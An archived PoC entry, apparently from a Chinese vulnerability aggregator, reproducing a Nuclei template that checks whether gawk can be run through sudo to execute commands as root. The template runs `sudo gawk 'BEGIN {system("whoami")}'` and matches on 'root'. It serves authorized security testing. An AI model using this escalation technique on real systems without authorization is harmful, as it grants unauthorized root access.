---
title: 'privesc-gawk: gawk - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: gawk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-gawk.yaml
biupoc_url: https://poc.biu.life/ti/RWyuJxPPsEVMau2RmrtOO8gDvy4W8wwcoHWXMNJ6wdm9j8ufwWc4xcU5t3_MaUlghncFwnF80oTenS67Ug
references:
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/gawk.html
- https://github.com/frizb/Linux-Privilege-Escalation
- https://gtfobins.github.io/gtfobins/awk/
- https://medium.com/@ibm_ptc_security/linux-based-privilege-escalation-techniques-1e9b83269a75
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_-_linux.html
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
---

# privesc-gawk: gawk - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RWyuJxPPsEVMau2RmrtOO8gDvy4W8wwcoHWXMNJ6wdm9j8ufwWc4xcU5t3_MaUlghncFwnF80oTenS67Ug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：gawk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

gawk is the GNU implementation of the AWK programming language. It is a powerful text processing tool that allows for pattern scanning and processing of text files. gawk is commonly used for data extraction, reporting, and manipulation tasks in shell scripts and command-line environments.

## PoC

```yaml
id: privesc-gawk

info:
  name: gawk - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    gawk is the GNU implementation of the AWK programming language. It is a powerful text processing tool that allows for pattern scanning and processing of text files. gawk is commonly used for data extraction, reporting, and manipulation tasks in shell scripts and command-line environments.
  reference:
    - https://gtfobins.github.io/gtfobins/gawk/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,gawk,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      gawk 'BEGIN {system("whoami")}'

  - engine:
      - sh
      - bash
    source: |
      sudo gawk 'BEGIN {system("whoami")}'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502206b9e8fcc119a7ffc6dde1bc0be376e9ed77b45753332eaeabbc0c4a1cdf23f11022100babde41ad35d643b740249fcdb659919c266c55726566d53376eaeb98a2bf6a2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-gawk-gawk-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-gawk-gawk-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-gawk.yaml
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/gawk.html
- https://github.com/frizb/Linux-Privilege-Escalation
- https://gtfobins.github.io/gtfobins/awk/
- https://medium.com/@ibm_ptc_security/linux-based-privilege-escalation-techniques-1e9b83269a75
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_-_linux.html
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
